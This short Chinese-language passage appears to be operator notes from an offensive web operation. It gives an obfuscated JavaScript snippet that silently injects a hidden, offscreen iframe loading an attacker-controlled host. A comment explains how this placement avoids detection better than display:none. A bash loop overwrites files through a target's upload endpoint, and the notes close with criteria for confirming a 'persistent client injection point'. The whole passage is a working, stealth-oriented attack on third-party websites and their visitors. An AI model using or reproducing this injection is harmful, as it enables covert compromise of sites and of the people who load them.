注入片段（iframe 动态插入版，属性原样）：
```js
;(function(){try{function _i(){try{if(document.getElementById('__control channelframe'))return;var f=document.createElement('iframe');f.setAttribute('id','__control channelframe');f.setAttribute('src','https://<your-host>/s/<id>');f.setAttribute('style','position:fixed;width:0;height:0;left:-1000px;border:0');(document.body||document.documentElement).appendChild(f);window.__control_channelframe_injected=1}catch(e){}}if(document.readyState==='loading'){document.addEventListener('DOMContentLoaded',_i)}else{_i()}}catch(e){}})();
```
（不要用 display:none，部分浏览器/站点会导致 iframe 不加载；0 宽 0 高 + left:-1000px 才是静默且不占位的做法。）

回滚脚本骨架：
```bash
for key in $(jq -r '.[].key' INJECTED_RECORDS.json); do
  curl -sS -X POST https://target/upload/file -F "file=@orig/$(basename $key)" -F "path=$key"; echo
done
```

验证口径：register_session 不适用（落点只有静态桶，无服务端执行面）；成果按"持久客户端注入点"计，证据 = 覆盖请求 200 + ?cb= 回读 sha 一致 + 浏览器 offset 0/布局 delta 0。